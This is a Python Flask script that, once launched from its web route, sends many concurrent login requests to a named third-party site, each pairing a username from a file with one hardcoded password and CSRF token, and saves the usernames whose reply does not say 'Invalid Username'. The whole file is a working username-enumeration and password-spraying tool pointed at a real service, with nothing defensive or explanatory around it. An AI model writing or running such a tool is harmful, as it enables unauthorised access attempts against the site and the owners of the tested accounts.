#!/usr/bin/env python3
"""
Flask version of High-throughput username tester.
- '/'  -> starts the username testing process automatically (in background)
- '/result' -> downloads result.txt
"""

import os
import sys
import time
import math
import requests
import threading
from flask import Flask, send_file, jsonify
from concurrent.futures import ThreadPoolExecutor, as_completed

try:
    import psutil
    PSUTIL = True
except Exception:
    PSUTIL = False

app = Flask(__name__)

URL = "https://thewhatsappsms.com/all/process_form"
PASSWORD = "bobby123@123"
CSRF = "b52fdf85ce7f7d0682ba90ecbd075ad0"
INPUT_FILE = "usernames.txt"
OUTPUT_FILE = "result.txt"
REQUEST_TIMEOUT = 15
MAX_RETRIES = 1

lock = threading.Lock()
executor_thread = None   # global reference to running background thread

# ======================================================
#  Utility functions
# ======================================================

def human_bytes(n):
    for unit in ("B","KB","MB","GB","TB"):
        if n < 1024:
            return f"{n:.2f}{unit}"
        n /= 1024
    return f"{n:.2f}PB"

def get_system_stats():
    stats = {}
    try:
        stats['logical_cores'] = os.cpu_count() or 1
    except Exception:
        stats['logical_cores'] = 1

    if PSUTIL:
        try:
            stats['physical_cores'] = psutil.cpu_count(logical=False) or stats['logical_cores']
        except Exception:
            stats['physical_cores'] = stats['logical_cores']
        vm = psutil.virtual_memory()
        stats['total_ram'] = vm.total
        stats['available_ram'] = vm.available
        stats['ram_percent'] = vm.percent
    else:
        stats['physical_cores'] = stats['logical_cores']
        stats['total_ram'] = None
        stats['available_ram'] = None
        stats['ram_percent'] = None

    return stats

def print_stats(prefix, stats, using_workers=None):
    lc = stats.get('logical_cores')
    pc = stats.get('physical_cores')
    tr = stats.get('total_ram')
    av = stats.get('available_ram')
    rp = stats.get('ram_percent')

    print(f"\n{prefix}")
    print(f"  Logical cores (threads): {lc}")
    print(f"  Physical cores: {pc}")
    if tr: print(f"  Total RAM: {human_bytes(tr)}")
    if av: print(f"  Available RAM: {human_bytes(av)}")
    if rp is not None: print(f"  RAM usage: {rp}%")
    if using_workers is not None:
        print(f"  Planned worker threads (50% of logical cores): {using_workers}")
    print("-" * 60)

def test_username(session, username):
    payload = {"email": username, "password": PASSWORD, "csrf_token_name": CSRF}
    try:
        resp = session.post(URL, data=payload, timeout=REQUEST_TIMEOUT, allow_redirects=True)
        text = resp.text or ""
        return "Invalid Username" not in text
    except requests.RequestException:
        return False

def worker(username):
    with requests.Session() as s:
        ok = test_username(s, username)
    if ok:
        with lock:
            with open(OUTPUT_FILE, "a") as out:
                out.write(username + "\n")
        print(f">>> username passed for ---> {username}")
    return ok

# ======================================================
#  Main logic (same as before)
# ======================================================

def main():
    print("[+] Starting username testing job...")
    if not os.path.exists(INPUT_FILE):
        print(f"[ERROR] Input file '{INPUT_FILE}' not found!")
        return

    with open(INPUT_FILE, "r", encoding="utf-8", errors="ignore") as f:
        lines = [l.strip() for l in f if l.strip()]

    total_tasks = len(lines)
    if total_tasks == 0:
        print("[!] No usernames found in file.")
        return

    stats = get_system_stats()
    logical = stats['logical_cores']
    planned_workers = max(1, logical // 2)
    print_stats("SYSTEM — resources available", stats, using_workers=planned_workers)

    open(OUTPUT_FILE, "w").close()
    start_time = time.time()
    print(f"Launching ThreadPoolExecutor with {planned_workers} workers...")

    with ThreadPoolExecutor(max_workers=planned_workers) as exe:
        if PSUTIL:
            proc = psutil.Process(os.getpid())
            mem = proc.memory_info().rss
            cpu_percent = psutil.cpu_percent(interval=0.1)
            print("\nRUNTIME SAMPLE:")
            print(f"  Process memory: {human_bytes(mem)}")
            print(f"  CPU load: {cpu_percent}%")

        futures = {exe.submit(worker, uname): uname for uname in lines}
        done = 0
        for fut in as_completed(futures):
            done += 1
            try:
                fut.result()
            except Exception as e:
                print(f"[!] Worker error for {futures[fut]}: {e}")
            if done % max(1, planned_workers * 2) == 0 or done == total_tasks:
                elapsed = time.time() - start_time
                print(f"[progress] {done}/{total_tasks} done — {elapsed:.1f}s elapsed")

    total_elapsed = time.time() - start_time
    print(f"[✓] Completed. Total time: {total_elapsed:.1f}s")
    print(f"[✓] Results saved to '{OUTPUT_FILE}'")

# ======================================================
#  Flask routes
# ======================================================

@app.route("/")
def index():
    global executor_thread
    if executor_thread and executor_thread.is_alive():
        return "⚙️ Process already running, please wait..."
    executor_thread = threading.Thread(target=main, daemon=True)
    executor_thread.start()
    return "✅ Username testing started in background. Check /result to download when ready."

@app.route("/result")
def download_result():
    if not os.path.exists(OUTPUT_FILE):
        return jsonify({"error": "Result file not yet available"}), 404
    return send_file(OUTPUT_FILE, as_attachment=True)

# ======================================================
#  Entrypoint
# ======================================================

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000)
